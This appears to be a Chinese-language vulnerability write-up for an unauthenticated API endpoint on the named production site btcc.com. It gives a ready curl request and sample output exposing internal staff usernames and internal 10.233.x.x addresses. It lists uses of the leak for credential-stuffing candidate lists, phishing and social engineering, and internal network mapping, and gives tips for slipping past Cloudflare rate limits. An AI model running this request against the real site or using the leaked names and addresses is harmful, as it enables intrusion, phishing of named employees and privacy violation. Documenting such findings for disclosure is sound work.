# BTCC /v2/draw/getLuckDrawInfo 匿名泄露抽奖配置与内部运维信息

## 前置
- 目标可达：https://www.btcc.com（同 /v2 生产网关）。
- **不需要**任何账号、Cookie、Authorization、验证码。
- 只发只读 GET，避免高频触发 CF。

## 请求
```bash
curl -sS -D - \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -H 'lang: en_US' \
  https://www.btcc.com/v2/draw/getLuckDrawInfo
```

## 判据
HTTP 200，body：
```json
{"code":"OK","msg":"success","data":{"drawList":[
 {"id":8,"name":"1ETH","drawRate":0.0,"drawBonus":0.0,"status":true,
  "createUser":"fxadmin","createIp":"0:0:0:0:0:0:0:1","createDate":"...",
  "updateUser":"alex","updateIp":"10.233.41.64","versionNo":...},
 {"id":7,"name":"5USDT",...,"updateUser":"mia.chen","updateIp":"10.233.44.43"},
 {"id":5,"name":"10000DOGE",...,"updateIp":"10.233.43.83"},
 {"id":4,"name":"0.5 USDT",...,"updateIp":"10.233.43.181"},
 {"id":1,"name":"1BTC",...,"updateIp":"10.233.41.224"}
],"drawRemainNum":"0"},"ok":true}
```
成立条件（缺一不可）：
1. 无凭据下 HTTP 200 且 `code=OK`；
2. `data.drawList[*]` 实际包含 `createUser` / `updateUser` / `updateIp` / `createIp` 字段；
3. 同族接口做阴性对照：`GET /v2/draw/getLuckDrawRecordInfo`、`GET /v2/draw/getCashDrawInfo` 无 token 均返回 `10005 登入已過期`（证明是单接口漏鉴权，而非整个 draw 模块匿名开放）。

## 泄露内容的价值
- **内部账号命名规律**：`fxadmin` / `alex` / `mia.chen` 等，可用于撞库前生成候选、社工/钓鱼称呼、判断外包与开发团队结构。
- **内网网段**：多个 `10.233.x.x` 地址（同一 /16），可推断 K8s/内网分区，配合其他 SSRF/信息泄露面做内网测绘。
- **业务配置**：drawRate/drawBonus/status/createDate/versionNo，可推断活动预算与上线时间线。

## 常见失败原因
1. `{"code":"10005","msg":"登入已過期"}`：目标已给该接口补鉴权，结论不再成立。
2. 403/challenge：命中 CF 边缘风控，降速或换出口重试。
3. 返回 200 但字段被裁剪（无 createUser/updateIp）：说明只做了脱敏而非鉴权，按信息泄露降级记录。
4. 误判"整个 draw 模块无鉴权"：务必做同族两接口的 10005 对照。